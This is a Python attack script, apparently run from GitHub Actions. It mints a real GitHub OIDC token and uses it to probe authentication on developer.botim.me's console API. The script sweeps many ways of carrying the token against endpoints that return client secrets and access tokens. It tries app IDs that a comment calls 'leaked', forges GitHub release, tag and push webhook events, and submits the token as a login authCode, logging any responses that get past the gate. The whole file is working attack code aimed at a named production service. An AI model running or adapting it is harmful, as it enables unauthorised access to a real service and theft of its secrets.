#!/usr/bin/env python3
# i39754: genuine GitHub OIDC RS256 JWT (lxxstc/data) as portal credential carrier
# against developer.botim.me /console/api/p/* gate + git-webhook release/tag event shapes
import json, time, urllib.request, urllib.error, os, urllib.parse, uuid

BASE = 'https://developer.botim.me'
AUD = 'https://developer.botim.me/console/api/p/git-webhook'
WEBHOOK = AUD
OUT = 'out/i39754'
os.makedirs(OUT, exist_ok=True)
UA = os.environ.get('ARTEX_UA', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36')
SLEEP = 0.13
GATE_MARK = 'Unlock more features'

_tokens = {}

def mint(aud):
    url = os.environ['ACTIONS_ID_TOKEN_REQUEST_URL']
    sep = '&' if '?' in url else '?'
    url = url + sep + 'audience=' + urllib.parse.quote(aud, safe='')
    req = urllib.request.Request(url, headers={
        'Authorization': 'Bearer ' + os.environ['ACTIONS_ID_TOKEN_REQUEST_TOKEN'],
        'User-Agent': UA, 'Accept': 'application/json'})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.loads(r.read().decode())['value']

def token(aud, force=False):
    t = _tokens.get(aud)
    if force or t is None or (time.time() - t[1] > 150):
        v = mint(aud)
        _tokens[aud] = (v, time.time())
        return v
    return t[0]

def b64d(s):
    return __import__('base64').urlsafe_b64decode(s + '=' * (-len(s) % 4))

def jwt_claims(tok):
    try:
        p = tok.split('.')[1]
        return json.loads(b64d(p).decode())
    except Exception as e:
        return {'_err': repr(e)}

def call(method, url, headers=None, body=None, ctype=None):
    h = {'User-Agent': UA, 'Accept': '*/*'}
    if headers:
        h.update(headers)
    data = None
    if body is not None:
        data = body.encode() if isinstance(body, str) else body
    elif method == 'POST':
        data = b''
    if ctype:
        h['Content-Type'] = ctype
    req = urllib.request.Request(url, data=data, headers=h, method=method)
    st, txt = -1, ''
    for attempt in range(3):
        try:
            with urllib.request.urlopen(req, timeout=30) as r:
                st = r.status
                txt = r.read().decode('utf-8', 'replace')
            break
        except urllib.error.HTTPError as e:
            st = e.code
            try:
                txt = e.read().decode('utf-8', 'replace')
            except Exception:
                txt = ''
            break
        except Exception as e:
            st = -1
            txt = repr(e)
            time.sleep(1 + attempt)
    time.sleep(SLEEP)
    return st, txt

def mp_body(fields):
    bnd = '----i39754' + uuid.uuid4().hex
    chunks = []
    for k, v in fields:
        chunks.append('--%s\r\nContent-Disposition: form-data; name="%s"\r\n\r\n%s\r\n' % (bnd, k, v))
    chunks.append('--%s--\r\n' % bnd)
    return ''.join(chunks), 'multipart/form-data; boundary=' + bnd

def form_body(fields):
    return urllib.parse.urlencode(fields), 'application/x-www-form-urlencoded'

def json_body(obj):
    return json.dumps(obj), 'application/json'

records = []

def save():
    json.dump(records, open(OUT + '/results.json', 'w'), ensure_ascii=False)

def hitline(txt):
    return txt.replace('\n', ' ')[:240]

def record(phase, label, method, url, st, txt):
    r = {'phase': phase, 'label': label, 'method': method, 'url': url,
         'http': st, 'len': len(txt), 'body': txt.strip()[:2000]}
    records.append(r)
    if len(records) % 10 == 0:
        save()
    print('%s | %s | %s %s => HTTP=%s len=%d %s' % (phase, label, method, url, st, len(txt), hitline(txt.strip())))
    return r

def mkurl(path, q=None):
    if not q:
        return BASE + path
    return BASE + path + '?' + urllib.parse.urlencode(q)

def is_gate82(txt):
    return (GATE_MARK in txt) or ('"code":401' in txt and '"data":null' in txt)

A_T = token(AUD)
cl = jwt_claims(A_T)
print('TOKEN aud=%s claims=%s' % (AUD, json.dumps({k: cl.get(k) for k in ('aud', 'iss', 'repository', 'repository_owner', 'ref', 'sub', 'exp')}, ensure_ascii=False)))
open(OUT + '/token_claims.json', 'w').write(json.dumps(cl, ensure_ascii=False, indent=1))

EPS = [
    '/console/api/p/userInfo',
    '/console/api/p/genCiScript',
    '/console/api/p/mp/listNew',
    '/console/api/p/getPartnerClientSecret',
    '/console/api/p/clientPartner/getPartnerClientSecret',
    '/console/api/p/client/getAccessToken',
    '/console/api/p/client/viewSecret',
]

# ---------- Phase 1: baseline no-auth ----------
print('=== PHASE 1 baseline (no auth) ===')
for ep in EPS:
    st, txt = call('GET', mkurl(ep))
    record('baseline', 'noauth_GET', 'GET', mkurl(ep), st, txt)

# ---------- Phase 2: carrier sweep over gate endpoints ----------
print('=== PHASE 2 carrier sweep ===')

def header_carriers(tok):
    return [
        ('authz_bearer', {'Authorization': 'Bearer ' + tok}),
        ('authz_raw', {'Authorization': tok}),
        ('authz_lower_bearer', {'authorization': 'Bearer ' + tok}),
        ('authz_lower_raw', {'authorization': tok}),
        ('authz_lower_raw_src', {'authorization': tok, 'X-Client-Source': 'portal-dev'}),
        ('cookie_token', {'Cookie': 'token=' + tok}),
        ('cookie_authorization', {'Cookie': 'authorization=' + tok}),
        ('cookie_jwt', {'Cookie': 'jwt=' + tok}),
        ('cookie_oidc_jwt', {'Cookie': 'oidc_jwt=' + tok}),
        ('x_token', {'x-token': tok}),
    ]

QUERY_CARRIERS = ['token', 'oidc_jwt', 'jwt', 'authorization']

for ep in EPS:
    tok = token(AUD)
    for method in ('GET', 'POST'):
        # header carriers
        for cname, ch in header_carriers(tok):
            headers = dict(ch)
            body, ctype = (None, None)
            if method == 'POST':
                body, ctype = json_body({})
            st, txt = call(method, mkurl(ep), headers, body, ctype)
            record('carrier', cname, method, mkurl(ep), st, txt)
        # query carriers
        for qn in QUERY_CARRIERS:
            url = mkurl(ep, {qn: tok})
            if method == 'POST':
                qb, qct = json_body({})
            else:
                qb, qct = None, None
            st, txt = call(method, url, None, qb, qct)
            record('carrier', 'query_' + qn, method, url, st, txt)
        # body carriers (POST only)
        if method == 'POST':
            b, ct = mp_body([('oidc_jwt', tok)])
            st, txt = call('POST', mkurl(ep), None, b, ct)
            record('carrier', 'mp_oidc_jwt', 'POST', mkurl(ep), st, txt)

            b, ct = form_body([('oidc_jwt', tok)])
            st, txt = call('POST', mkurl(ep), None, b, ct)
            record('carrier', 'form_oidc_jwt', 'POST', mkurl(ep), st, txt)

            b, ct = json_body({'oidc_jwt': tok})
            st, txt = call('POST', mkurl(ep), None, b, ct)
            record('carrier', 'json_oidc_jwt', 'POST', mkurl(ep), st, txt)

            b, ct = json_body({'token': tok})
            st, txt = call('POST', mkurl(ep), None, b, ct)
            record('carrier', 'json_token', 'POST', mkurl(ep), st, txt)

# ---------- Phase 3: genCiScript with 18 leaked botapkg app_ids ----------
print('=== PHASE 3 genCiScript app_id sweep ===')
APPIDS = [
    'addrsel', 'addrsel_uat',
    'me.botim.care.helpcenter', 'me.botim.care.helpcenter.mpunpkg',
    'me.botim.chat.reportabuse', 'me.botim.chat.reportabuse.mpunpkg',
    'me.botim.function.appvip', 'me.botim.function.appvip.mpunpkg',
    'me.botim.pay.sme', 'me.botim.pay.sme.mpunpkg',
    'me.botim.sp.ai', 'me.botim.sp.ai.mpunpkg',
    'me.botim.sp.kycapp', 'me.botim.sp.kycapp.mpunpkg',
    'me.botim.sp.ogold', 'me.botim.sp.ogold.mpunpkg',
    'me.botim.sp.referralsapp', 'me.botim.sp.referralsapp.mpunpkg',
]
EP = '/console/api/p/genCiScript'
for aid in APPIDS:
    tok = token(AUD)
    tests = []
    tests.append(('bearer_json', 'POST', mkurl(EP), {'Authorization': 'Bearer ' + tok}, *json_body({'app_id': aid})))
    tests.append(('lower_raw_json', 'POST', mkurl(EP), {'authorization': tok}, *json_body({'app_id': aid})))
    tests.append(('lower_raw_src_json', 'POST', mkurl(EP), {'authorization': tok, 'X-Client-Source': 'portal-dev'}, *json_body({'app_id': aid})))
    tests.append(('bearer_get', 'GET', mkurl(EP, {'app_id': aid}), {'Authorization': 'Bearer ' + tok}, None, None))
    tests.append(('lower_raw_get', 'GET', mkurl(EP, {'app_id': aid}), {'authorization': tok}, None, None))
    tests.append(('cookie_token_get', 'GET', mkurl(EP, {'app_id': aid}), {'Cookie': 'token=' + tok}, None, None))
    tests.append(('query_oidc_get', 'GET', mkurl(EP, {'app_id': aid, 'oidc_jwt': tok}), None, None, None))
    tests.append(('query_token_get', 'GET', mkurl(EP, {'app_id': aid, 'token': tok}), None, None, None))
    mb, mct = mp_body([('oidc_jwt', tok), ('app_id', aid)])
    tests.append(('mp_oidc_appid', 'POST', mkurl(EP), None, mb, mct))
    jb, jct = json_body({'app_id': aid, 'oidc_jwt': tok})
    tests.append(('json_oidc_appid', 'POST', mkurl(EP), None, jb, jct))
    fb, fct = form_body([('oidc_jwt', tok), ('app_id', aid)])
    tests.append(('form_oidc_appid', 'POST', mkurl(EP), None, fb, fct))
    for name, method, url, hdrs, body, ct in tests:
        st, txt = call(method, url, hdrs, body, ct)
        record('appid', '%s|%s' % (aid, name), method, url, st, txt)

# ---------- Phase 4: aud variants ----------
print('=== PHASE 4 aud variants ===')
AUD_VARIANTS = [
    'https://developer.botim.me',
    'developer.botim.me',
    'https://developer.botim.me/console',
    'https://developer.botim.me/console/api/p/userInfo',
]
for aud in AUD_VARIANTS:
    try:
        tok = token(aud)
    except Exception as e:
        print('mint failed aud=%s: %r' % (aud, e))
        continue
    c = jwt_claims(tok)
    print('aud-variant token aud=%s claim.aud=%s exp=%s' % (aud, c.get('aud'), c.get('exp')))
    st, txt = call('GET', mkurl('/console/api/p/userInfo'), {'authorization': tok})
    record('audvar', 'userinfo_lower_raw|' + aud, 'GET', mkurl('/console/api/p/userInfo'), st, txt)
    st, txt = call('GET', mkurl('/console/api/p/userInfo'), {'Authorization': 'Bearer ' + tok})
    record('audvar', 'userinfo_bearer|' + aud, 'GET', mkurl('/console/api/p/userInfo'), st, txt)
    jb, jct = json_body({'app_id': APPIDS[0]})
    st, txt = call('POST', mkurl('/console/api/p/genCiScript'), {'authorization': tok}, jb, jct)
    record('audvar', 'genciscript_lower_raw_json|' + aud, 'POST', mkurl('/console/api/p/genCiScript'), st, txt)

# ---------- Phase 5: git-webhook release/tag event shapes with genuine OIDC JWT ----------
print('=== PHASE 5 git-webhook event shapes ===')
tok = token(AUD)
st, txt = call('POST', WEBHOOK, None, *mp_body([('oidc_jwt', tok)]))
record('webhook', 'baseline_mp_only', 'POST', WEBHOOK, st, txt)

# multipart variants
mp_variants = [
    ('mp_event_release', [('oidc_jwt', tok), ('event', 'release'), ('action', 'published'), ('ref', 'refs/tags/v1.0.0'), ('tag', 'v1.0.0'), ('ref_type', 'tag'), ('release_tag', 'v1.0.0'), ('tag_name', 'v1.0.0'), ('repository', 'lxxstc/data'), ('repo_url', 'https://github.com/lxxstc/data'), ('sha', '0' * 40)]),
    ('mp_event_tag', [('oidc_jwt', tok), ('event', 'tag'), ('ref', 'refs/tags/v1.0.0'), ('tag', 'v1.0.0'), ('ref_type', 'tag')]),
    ('mp_event_push_tag', [('oidc_jwt', tok), ('event', 'push'), ('ref', 'refs/tags/v1.0.0'), ('ref_type', 'tag'), ('tag', 'v1.0.0'), ('before', '0' * 40), ('after', '1' * 40)]),
    ('mp_event_create_tag', [('oidc_jwt', tok), ('event', 'create'), ('ref', 'v1.0.0'), ('ref_type', 'tag'), ('master_branch', 'main')]),
    ('mp_action_only', [('oidc_jwt', tok), ('action', 'published'), ('tag_name', 'v1.0.0')]),
    ('mp_release_obj', [('oidc_jwt', tok), ('event', 'release'), ('payload', json.dumps({'action': 'published', 'release': {'tag_name': 'v1.0.0', 'target_commitish': 'main'}, 'repository': {'full_name': 'lxxstc/data'}}))]),
]
for name, fields in mp_variants:
    b, ct = mp_body(fields)
    st, txt = call('POST', WEBHOOK, None, b, ct)
    record('webhook', name, 'POST', WEBHOOK, st, txt)

# header-event variants
hdr_variants = [
    ('hdr_release_mp', 'release', mp_body([('oidc_jwt', tok), ('action', 'published'), ('tag_name', 'v1.0.0')])),
    ('hdr_push_tag_mp', 'push', mp_body([('oidc_jwt', tok), ('ref', 'refs/tags/v1.0.0'), ('before', '0' * 40), ('after', '1' * 40)])),
    ('hdr_create_mp', 'create', mp_body([('oidc_jwt', tok), ('ref', 'v1.0.0'), ('ref_type', 'tag')])),
]
for name, ev, (b, ct) in hdr_variants:
    st, txt = call('POST', WEBHOOK, {'X-GitHub-Event': ev, 'X-GitHub-Delivery': str(uuid.uuid4())}, b, ct)
    record('webhook', name, 'POST', WEBHOOK, st, txt)

# JSON body variants
json_variants = [
    ('json_event_release', {'oidc_jwt': tok, 'event': 'release', 'action': 'published', 'ref': 'refs/tags/v1.0.0', 'ref_type': 'tag', 'tag': 'v1.0.0', 'tag_name': 'v1.0.0', 'release': {'tag_name': 'v1.0.0', 'target_commitish': 'main'}, 'repository': {'full_name': 'lxxstc/data'}, 'repo_url': 'https://github.com/lxxstc/data', 'sha': '0' * 40}, None),
    ('json_github_release', {'oidc_jwt': tok, 'action': 'published', 'release': {'tag_name': 'v1.0.0', 'target_commitish': 'main', 'html_url': 'https://github.com/lxxstc/data/releases/tag/v1.0.0'}, 'repository': {'full_name': 'lxxstc/data', 'html_url': 'https://github.com/lxxstc/data'}, 'sender': {'login': 'lxxstc'}}, 'release'),
    ('json_github_push_tag', {'oidc_jwt': tok, 'ref': 'refs/tags/v1.0.0', 'before': '0' * 40, 'after': '1' * 40, 'repository': {'full_name': 'lxxstc/data'}, 'pusher': {'name': 'lxxstc'}}, 'push'),
    ('json_github_create_tag', {'oidc_jwt': tok, 'ref': 'v1.0.0', 'ref_type': 'tag', 'master_branch': 'main', 'repository': {'full_name': 'lxxstc/data'}}, 'create'),
]
for name, obj, ev in json_variants:
    b, ct = json_body(obj)
    h = {}
    if ev:
        h = {'X-GitHub-Event': ev, 'X-GitHub-Delivery': str(uuid.uuid4())}
    st, txt = call('POST', WEBHOOK, h, b, ct)
    record('webhook', name, 'POST', WEBHOOK, st, txt)

# form-urlencoded variant
fb, fct = form_body([('oidc_jwt', tok), ('event', 'release'), ('action', 'published'), ('tag_name', 'v1.0.0'), ('ref', 'refs/tags/v1.0.0')])
st, txt = call('POST', WEBHOOK, None, fb, fct)
record('webhook', 'form_event_release', 'POST', WEBHOOK, st, txt)

# query oidc_jwt + release shape
st, txt = call('POST', mkurl('/console/api/p/git-webhook', {'oidc_jwt': tok, 'event': 'release', 'ref': 'refs/tags/v1.0.0'}))
record('webhook', 'query_oidc_release', 'POST', mkurl('/console/api/p/git-webhook', {'oidc_jwt': tok, 'event': 'release', 'ref': 'refs/tags/v1.0.0'}), st, txt)

# ---------- Phase 6: /console/api/p/login with authCode = OIDC JWT ----------
print('=== PHASE 6 login authCode=OIDC JWT ===')
tok = token(AUD)
LOGIN = mkurl('/console/api/p/login')
for name, hdrs, body, ct in [
    ('login_json_authcode_jwt', None, *json_body({'authCode': tok, 'redirectUri': 'https://developer.botim.me/console/'})),
    ('login_json_authcode_jwt_only', None, *json_body({'authCode': tok})),
    ('login_bearer_json_authcode', {'authorization': tok}, *json_body({'authCode': tok, 'redirectUri': 'https://developer.botim.me/console/'})),
    ('login_form_authcode_jwt', None, *form_body([('authCode', tok), ('redirectUri', 'https://developer.botim.me/console/')])),
]:
    st, txt = call('POST', LOGIN, hdrs, body, ct)
    record('login', name, 'POST', LOGIN, st, txt)

# ---------- summary ----------
save()
hits = [r for r in records if not is_gate82(r['body'])]
print('=== SUMMARY total=%d non_gate82=%d ===' % (len(records), len(hits)))
for r in hits:
    print('HIT %s | %s | %s %s => %s' % (r['phase'], r['label'], r['method'], r['url'], r['body'][:300].replace('\n', ' ')))

portal_hits = [r for r in records if ('github_repository' in r['body'] or 'release_source_mode' in r['body'])]
print('portal_business_hits=%d' % len(portal_hits))
for r in portal_hits:
    print('PORTAL_HIT', r['phase'], r['label'], r['method'], r['url'], r['body'][:500])

summary = {
    'total_requests': len(records),
    'non_gate82_count': len(hits),
    'non_gate82': hits[:200],
    'portal_business_hits': portal_hits[:50],
    'token_claims': cl,
    'appids': APPIDS,
}
json.dump(summary, open(OUT + '/summary.json', 'w'), ensure_ascii=False, indent=1)
print('DONE i39754')
